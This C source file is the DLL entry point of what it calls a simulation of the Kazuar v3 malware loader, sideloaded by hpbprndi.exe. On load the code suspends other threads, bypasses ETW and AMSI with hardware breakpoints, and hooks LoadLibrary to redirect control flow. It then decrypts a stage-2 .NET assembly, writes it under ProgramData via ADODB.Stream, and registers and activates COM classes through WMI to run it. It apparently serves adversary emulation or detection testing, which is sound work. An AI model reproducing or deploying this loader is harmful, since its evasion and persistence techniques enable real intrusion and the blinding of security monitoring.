// dllmain.c — Kazuar v3 Loader Simulation Entry Point
// Full Stage 1 flow: Evasion → Decrypt → COM folder → ADODB write → COM register → Activate
// hpbprndi.exe -> hpbprndiLOC.dll (this DLL)
#include "global.h"

// Stage 1 COM payload operations (called after evasion setup)
void ExecuteStage1Payload(void) {
    DebugLog("[Stage1] === COM Payload Operations ===");

#ifdef ENABLE_DECRYPT_PAYLOAD
    // Step A: Decrypt the .NET assembly (jtjdypzmb.yqg) in memory
    DebugLog("[Stage1] Decrypting Stage 2 .NET assembly...");
    BYTE* pDecrypted = NULL;
    DWORD cbDecrypted = 0;

    // In real Kazuar, the encrypted file path comes from the sideloading dir
    // For simulation, we look for a test payload in current directory
    WCHAR wszPayloadPath[MAX_PATH];
    GetModuleFileNameW(NULL, wszPayloadPath, MAX_PATH);
    // Replace exe filename with encrypted payload name
    WCHAR* pSlash = wcsrchr(wszPayloadPath, L'\\');
    if (pSlash) wcscpy_s(pSlash + 1, MAX_PATH - (pSlash - wszPayloadPath + 1), L"encrypted_payload.bin");

    if (DecryptPayloadFile(wszPayloadPath, &pDecrypted, &cbDecrypted)) {
        DebugLog("[Stage1] .NET assembly decrypted in memory");
    } else {
        DebugLog("[Stage1] No encrypted payload found — skipping decrypt (simulation mode)");
    }
#endif

#ifdef ENABLE_WMI_REGISTRY
    // Step B: Copy ADODB.Stream registration HKCR → HKCU via WMI (wmiprvse.exe)
    DebugLog("[Stage1] WMI: Copying ADODB.Stream registration...");
    CopyADODBStreamRegistration();
#endif

#ifdef ENABLE_COM_FOLDER
    // Step C: Create staging folder via Shell COM (explorer.exe)
    DebugLog("[Stage1] Shell COM: Creating staging folder...");
    CreateFolderViaCOM(L"C:\\ProgramData", L"WindowsSupport");
    CreateFolderViaCOM(L"C:\\ProgramData\\WindowsSupport", L"Packages");
    CreateFolderViaCOM(L"C:\\ProgramData\\WindowsSupport\\Packages", L"Drivers");
#endif

#ifdef ENABLE_ADODB_WRITE
    // Step D: Write decrypted .NET assembly to disk via ADODB.Stream
#ifdef ENABLE_DECRYPT_PAYLOAD
    if (pDecrypted && cbDecrypted > 0) {
        DebugLog("[Stage1] ADODB.Stream: Writing .NET assembly to disk...");
        WriteFileViaADODB(
            L"C:\\ProgramData\\WindowsSupport\\Packages\\Drivers\\jtjdypzmb.yqg",
            pDecrypted, cbDecrypted);
    } else {
        DebugLog("[Stage1] ADODB.Stream: No decrypted data — writing simulation marker");
        const BYTE marker[] = "KAZUAR_SIM_STAGE2_PLACEHOLDER";
        WriteFileViaADODB(
            L"C:\\ProgramData\\WindowsSupport\\Packages\\Drivers\\jtjdypzmb.yqg",
            marker, sizeof(marker));
    }
#else
    DebugLog("[Stage1] ADODB.Stream: Writing simulation marker (decrypt disabled)");
    const BYTE marker[] = "KAZUAR_SIM_STAGE2_PLACEHOLDER";
    WriteFileViaADODB(
        L"C:\\ProgramData\\WindowsSupport\\Packages\\Drivers\\jtjdypzmb.yqg",
        marker, sizeof(marker));
#endif
#endif

#ifdef ENABLE_WMI_REGISTRY
    // Step E: Register 3 COM CLSIDs via WMI (wmiprvse.exe)
    DebugLog("[Stage1] WMI: Registering COM classes...");
    LPCWSTR wszAssemblyPath = L"C:\\ProgramData\\WindowsSupport\\Packages\\Drivers\\jtjdypzmb.yqg";
    RegisterCOMClass(L"{D6BCEDD7-8E53-4769-9826-24954C975AAC}", wszAssemblyPath);
    RegisterCOMClass(L"{045CE7DB-2160-4067-BB86-0D54E20FA95D}", wszAssemblyPath);
    RegisterCOMClass(L"{5806CA31-7A57-4125-AC69-4D597BD5FE38}", wszAssemblyPath);
#endif

#ifdef ENABLE_COM_ACTIVATE
    // Step F: Activate COM classes → mscoree.dll → CLR → dllhost.exe
    DebugLog("[Stage1] CoCreateInstance: Activating Stage 2...");
    ActivateCOMClasses();
#endif

#ifdef ENABLE_DECRYPT_PAYLOAD
    if (pDecrypted) FreeDecryptedPayload(pDecrypted);
#endif

    DebugLog("[Stage1] === COM Payload Operations complete ===");
}

BOOL WINAPI DllMain(HINSTANCE hinstDLL, DWORD fdwReason, LPVOID lpvReserved) {
    if (fdwReason != DLL_PROCESS_ATTACH)
        return TRUE;

    DebugLog("====== Kazuar v3 Loader Simulation — Stage 1 FULL ======");

    // --- Step 0: Suspend other threads (Fxmbrfqx) ---
#ifdef ENABLE_THREAD_SUSPEND
    DebugLog("[Stage1] Fxmbrfqx: Suspending other threads...");
    SuspendOtherThreads();
#endif

    // --- Step 1: Patchless ETW/AMSI bypass ---
#if defined(ENABLE_ETW_BYPASS) || defined(ENABLE_AMSI_BYPASS)
    DebugLog("[Stage1] Patchless ETW/AMSI bypass (HW breakpoints)...");
    BOOL bEtw = FALSE, bAmsi = FALSE;
#ifdef ENABLE_ETW_BYPASS
    bEtw = TRUE;
#endif
#ifdef ENABLE_AMSI_BYPASS
    bAmsi = TRUE;
#endif
    if (!SetupPatchlessBypass(bEtw, bAmsi)) {
        DebugLog("[-] Patchless bypass setup failed — continuing anyway");
    }
#endif

    // --- Step 2: Control Flow Redirection (Qtupnngh) ---
#ifdef ENABLE_CONTROL_FLOW_REDIRECT
    DebugLog("[Stage1] Qtupnngh: LoadLibrary Control Flow Redirection...");

    TargetFunction();
    g_pTargetAddress = (UINT_PTR)SearchTargetAddress((LPCVOID)g_pNearTargetAddress);
    if (!g_pTargetAddress) { DebugLog("[-] Target address not found"); goto done; }

    g_pReturnLoadLibrary = GetLoadLibraryReturnAddress();
    if (!g_pReturnLoadLibrary) { DebugLog("[-] LoadLibrary return address not found"); goto done; }

    g_lpSavedBytes = SaveOriginalBytes((LPCVOID)g_pReturnLoadLibrary, 13);
    if (!g_lpSavedBytes) { DebugLog("[-] Failed to save original bytes"); goto done; }

    if (!HookAtAddress((LPVOID)g_pReturnLoadLibrary, (LPVOID)g_pTargetAddress)) {
        DebugLog("[-] Hook failed"); goto done;
    }

    // LoadLibrary return → TargetFunction → UnhookAtAddress + MainRedirectTargetFunction
    // MainRedirectTargetFunction calls ExecuteStage1Payload()
#else
    DebugLog("[Stage1] CFR disabled — running payload directly");
    ExecuteStage1Payload();
#endif

done:
#ifdef ENABLE_THREAD_SUSPEND
    DebugLog("[Stage1] Resuming threads...");
    ResumeOtherThreads();
#endif

    DebugLog("====== Kazuar v3 Loader Simulation — Stage 1 done ======");
    return TRUE;
}
